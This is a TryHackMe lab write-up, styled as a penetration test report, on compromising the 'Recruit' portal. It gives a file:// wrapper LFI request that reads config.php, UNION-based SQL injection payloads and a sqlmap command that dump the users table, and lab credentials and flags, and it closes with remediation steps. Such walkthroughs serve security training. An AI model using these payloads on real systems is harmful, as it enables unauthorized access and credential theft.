# Recruit — Web Application Penetration Testing Report

[📖 قراءة التقرير بالعربية](README_AR.md) | [English Version](README.md)

---

## 📋 Overview & Metadata

| Attribute | Details |
| :--- | :--- |
| **Target Machine** | Recruit (TryHackMe — Premium Web Challenge) |
| **Room Description** | Infiltrate Recruit's new recruitment portal. Map the site, hunt for flaws, and gain unauthorized access. |
| **Target OS** | Linux (Ubuntu / Debian LAMP Stack) |
| **Difficulty** | Medium |
| **Assessment Type** | Web Application Penetration Testing & Role-Based Privilege Escalation |
| **Core Vulnerabilities** | Exposed Mail Logs (Information Disclosure), Local File Inclusion / PHP Wrapper Abuse (`file.php?cv=`), Hardcoded Credentials, UNION-Based SQL Injection |
| **User Flag** | `THM{LOGGED_IN_USER}` |
| **Admin Flag** | `THM{LOGGED_IN_ADM1N1}` |

---

## 🎯 Attack Chain

```mermaid
graph LR
    A["Nmap & Directory Enumeration (/api.php, /mail/mail.log)"] --> B["Identify CV Fetching Endpoint (file.php?cv=)"]
    B --> C["LFI via PHP Wrapper: file.php?cv=file://config.php"]
    C --> D["Extract Hardcoded HR Credentials (hr:hrpassword123)"]
    D --> E["Login as HR -> Capture User Flag (THM{LOGGED_IN_USER})"]
    E --> F["Test Candidate Search -> In-Band SQL Injection"]
    F --> G["UNION SELECT Payload -> Extract Admin Credentials (admin:admin@001admin)"]
    G --> H["Login as Administrator -> Capture Admin Flag (THM{LOGGED_IN_ADM1N1})"]
```

---

## 🔍 Vulnerability Summary

| Vulnerability | Severity | CWE | Affected Endpoint | Impact |
| :--- | :---: | :---: | :---: | :---: |
| **Local File Inclusion (LFI) / Wrapper Abuse** | Critical | CWE-98 | `/file.php?cv=` | Arbitrary local file disclosure and source code extraction |
| **SQL Injection (UNION-based)** | Critical | CWE-89 | `/search.php` / Candidate Search | Full database extraction, authentication bypass & credential theft |
| **Sensitive Log File Exposure** | Medium | CWE-532 | `/mail/mail.log` | Exposure of internal developer communication and deployment details |
| **Hardcoded Cleartext Credentials** | High | CWE-798 | `/config.php` | Direct horizontal access to internal staff accounts |

---

## 🛠️ Step-by-Step Technical Walkthrough

### Phase 1: Reconnaissance & Web Enumeration

We begin by scanning the target host with **Nmap** to detect exposed services:

```bash
nmap -sV -sC -p- -T4 <TARGET_IP>
```

**Port Scan Results:**
* `22/tcp` — OpenSSH (Debian/Ubuntu)
* `80/tcp` — Apache httpd 2.4.x / PHP 8.x (Web application portal)

Navigating to `http://<TARGET_IP>/` in the browser reveals the homepage of the **Recruit Portal**, an internal web platform designed for HR staff to review candidate submissions and for administrators to oversee hiring decisions.

#### Directory & File Brute-Forcing

Next, we run `gobuster` or `feroxbuster` to identify hidden directories and exposed PHP scripts:

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,log,bak
```

**Discovered Paths:**
* `/index.php` / `/login.php` — Portal authentication interface
* `/api.php` — API documentation and endpoint references
* `/file.php` — File retrieval script
* `/config.php` — Application configuration file (returns HTTP 200 blank response)
* `/mail/` — Exposed directory containing `mail.log`

#### Inspecting `/mail/mail.log` and `/api.php`

1. Requesting `http://<TARGET_IP>/mail/mail.log` displays leaked system mail records:
   * Internal communications between system developers discussing the deployment of the portal.
   * Mentions that initial testing credentials for HR personnel have been temporarily stored in `config.php`.
2. Inspecting `http://<TARGET_IP>/api.php`:
   * The page outlines API endpoints and an FAQ section.
   * Under the file management documentation, it specifies that candidate CV files are retrieved via:
     ```text
     /file.php?cv=<URL>
     ```

---

### Phase 2: Exploiting Local File Inclusion (LFI) via Wrappers

The parameter `cv` in `/file.php` appears to fetch files based on a supplied URI. Directly attempting directory traversal (`../../config.php`) or direct HTTP requests may fail due to URL scheme sanitization.

However, the application allows the `file://` protocol stream wrapper:

```text
http://<TARGET_IP>/file.php?cv=file://config.php
```
*(Or by using absolute server path `file:///var/www/html/config.php`)*

Executing this request renders the source code of `config.php` directly in the response:

```php
<?php
// Database & Test Credentials
$db_host = "localhost";
$db_user = "recruit_user";
$db_pass = "********";
$db_name = "recruit_db";

// Temporary HR Credentials
$hr_user = "hr";
$hr_pass = "hrpassword123";
?>
```

**Extracted Credentials:**
* **Username:** `hr`
* **Password:** `hrpassword123`

---

### Phase 3: Initial Foothold & Capturing the User Flag

1. Navigate back to the portal login page (`http://<TARGET_IP>/login.php`).
2. Submit the recovered credentials:
   * **Username:** `hr`
   * **Password:** `hrpassword123`
3. Authentication succeeds, and the browser redirects to the HR Candidate Dashboard (`dashboard.php`).
4. At the top of the user dashboard, the first objective flag is proudly displayed:

```text
THM{LOGGED_IN_USER}
```

---

### Phase 4: Authenticated SQL Injection & Admin Credential Harvesting

Inside the HR dashboard, there is a candidate application management interface with a search field (e.g., searching by candidate name, skill, or ID).

#### Testing for SQL Injection

Intercepting the search request with **Burp Suite** or injecting directly into the input:

```sql
test'
```

The application returns a database syntax error or fails to render, confirming that user input is directly concatenated into a dynamic SQL query without parameterization.

#### Determining Column Count with UNION SELECT

We test the query structure to determine the number of returned columns:

```sql
' ORDER BY 1-- -
' ORDER BY 4-- -
' ORDER BY 5-- -  <-- Returns error, indicating 4 columns exist
```

Next, test which column reflects data on the page:

```sql
' UNION SELECT 1,2,3,4-- -
```

#### Extracting Admin Credentials from `users` Table

Querying database schemas and the `users` table:

```sql
' UNION SELECT 1,password,3,username FROM users-- -
```

The rendered search results display the stored user accounts and plaintext/hashed credentials:

```text
Username: admin
Password: admin@001admin
```

*(Note: The extraction can also be automated by saving the Burp Suite POST request to `search.req` and executing `sqlmap -r search.req --batch --dump`)*.

---

### Phase 5: Administrative Privilege Escalation & Admin Flag

1. Log out of the current `hr` session via the dashboard navigation.
2. At the login interface (`/login.php`), authenticate with the compromised administrative credentials:
   * **Username:** `admin`
   * **Password:** `admin@001admin`
3. We are redirected to the **Administrator Overview Panel**.
4. With administrator privileges verified, the final challenge flag is revealed:

```text
THM{LOGGED_IN_ADM1N1}
```

---

## 🛡️ Remediation & Defensive Hardening

1. **Eliminate Local File Inclusion (LFI):**
   * Do not accept raw file paths or protocol wrappers from user input.
   * If remote or local file fetching is necessary, implement a strict whitelist of allowed IDs mapped server-side to static paths.
   * Disable PHP wrapper support for URL fopen (`allow_url_fopen = Off` and `allow_url_include = Off` in `php.ini`).
2. **Prevent SQL Injection via Prepared Statements:**
   * Replace all string-concatenated database queries with **Parameterized Queries (Prepared Statements)** using PDO or MySQLi:
     ```php
     $stmt = $pdo->prepare("SELECT id, name, status, role FROM candidates WHERE name LIKE :search");
     $stmt->execute(['search' => "%" . $searchTerm . "%"]);
     $results = $stmt->fetchAll();
     ```
3. **Restrict Access to Log Directories:**
   * Store system and mail logs outside the web root (`/var/log/mail.log` instead of `/var/www/html/mail/`).
   * Configure `.htaccess` or Nginx rules to deny public access to `.log`, `.bak`, and configuration files.
4. **Enforce Strong Password Hashing & MFA:**
   * Never store credentials in plaintext or hardcoded configuration files.
   * Use robust hashing algorithms such as **Argon2id** or **bcrypt** for all portal accounts.
   * Implement Multi-Factor Authentication (MFA) for administrative and HR accounts.

---

## 🗺️ MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Description |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | T1592 | Gather Victim Host Information | Directory brute-forcing and exposed log discovery (`mail.log`) |
| **Initial Access** | T1190 | Exploit Public-Facing Application | Abusing `file.php?cv=file://` protocol wrapper for LFI |
| **Credential Access** | T1552.001 | Unsecured Credentials: Credentials in Files | Extracting hardcoded HR credentials from `config.php` |
| **Credential Access** | T1190 / T1505 | SQL Injection Credential Dumping | Dumping administrator credentials from `users` table via UNION SQLi |
| **Privilege Escalation** | T1078.003 | Valid Accounts: Local Accounts | Authenticating as portal `admin` using compromised credentials |
